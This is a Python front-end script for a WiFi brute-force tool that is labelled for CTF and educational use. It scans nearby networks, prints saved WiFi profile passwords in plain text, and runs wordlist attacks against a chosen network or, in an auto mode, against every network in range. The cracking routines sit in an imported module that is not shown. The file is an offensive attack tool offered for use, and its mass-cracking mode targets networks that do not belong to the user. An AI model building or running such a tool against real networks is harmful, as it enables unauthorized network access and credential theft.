import sys
import os

sys.path.insert(0, os.path.dirname(__file__))

from bf.wifi_scanner import scan_networks, brute_force_wifi, get_saved_profiles, get_profile_key, scan_and_crack_all


def print_banner():
    print("""
╔══════════════════════════════════════════╗
║       WiFi BruteForce Tool - CTF         ║
╠══════════════════════════════════════════╣
║  For educational and CTF use only        ║
╚══════════════════════════════════════════╝
""")


def scan_and_display():
    print("[*] Scanning WiFi networks...\n")
    networks = scan_networks()

    if not networks:
        print("[-] No networks found")
        return []

    print(f"{'#':<4} {'SSID':<30} {'SIGNAL':<10} {'AUTH':<20} {'CIPHER':<15}")
    print("-" * 80)

    for i, net in enumerate(networks, 1):
        signal = net.get("signal", "N/A")
        auth = net.get("auth", "N/A")
        cipher = net.get("cipher", "N/A")
        ssid = net.get("ssid", "Hidden")
        print(f"{i:<4} {ssid:<30} {signal:<10} {auth:<20} {cipher:<15}")

    return networks


def show_saved_keys():
    print("[*] Saved WiFi profiles:\n")
    profiles = get_saved_profiles()

    if not profiles:
        print("[-] No saved profiles found")
        return

    print(f"{'#':<4} {'PROFILE':<30} {'KEY':<30}")
    print("-" * 65)

    for i, profile in enumerate(profiles, 1):
        key = get_profile_key(profile)
        key_display = key if key else "(protected)"
        print(f"{i:<4} {profile:<30} {key_display:<30}")


def main():
    print_banner()

    if len(sys.argv) > 1 and sys.argv[1] == "--saved":
        show_saved_keys()
        return

    if len(sys.argv) > 1 and sys.argv[1] == "--auto":
        wordlist = sys.argv[2] if len(sys.argv) > 2 else "rockyou.txt"
        if not os.path.exists(wordlist):
            print(f"[-] Wordlist not found: {wordlist}")
            return
        try:
            scan_and_crack_all(wordlist)
        except KeyboardInterrupt:
            print("\n[-] Stopped")
        return

    networks = scan_and_display()
    if not networks:
        return

    print(f"\n[A] Auto-scan & crack ALL networks")
    print(f"[0] Rescan")
    print(f"[S] Show saved keys & passwords")

    while True:
        try:
            choice = input("\nSelect (number/A/0/S): ").strip()

            if choice.lower() == "a":
                wordlist = input("Wordlist path: ").strip()
                if not os.path.exists(wordlist):
                    print("[-] File not found")
                    continue
                try:
                    scan_and_crack_all(wordlist)
                except KeyboardInterrupt:
                    print("\n[-] Stopped")
                return

            if choice.lower() == "s":
                show_saved_keys()
                continue

            if choice == "0":
                networks = scan_and_display()
                continue

            idx = int(choice) - 1
            if 0 <= idx < len(networks):
                break
            print("[-] Invalid selection")

        except ValueError:
            print("[-] Enter a number")
        except KeyboardInterrupt:
            print("\n[-] Cancelled")
            return

    target = networks[idx]
    print(f"\n[+] Target: {target['ssid']}")
    print(f"[+] Auth: {target.get('auth', 'N/A')}")
    print(f"[+] Signal: {target.get('signal', 'N/A')}")

    wordlist_path = input("\nWordlist path: ").strip()

    if not wordlist_path or not os.path.exists(wordlist_path):
        print("[-] Wordlist not found")
        return

    try:
        brute_force_wifi(target["ssid"], wordlist_path)
    except KeyboardInterrupt:
        print("\n[-] Stopped by user")


if __name__ == "__main__":
    main()
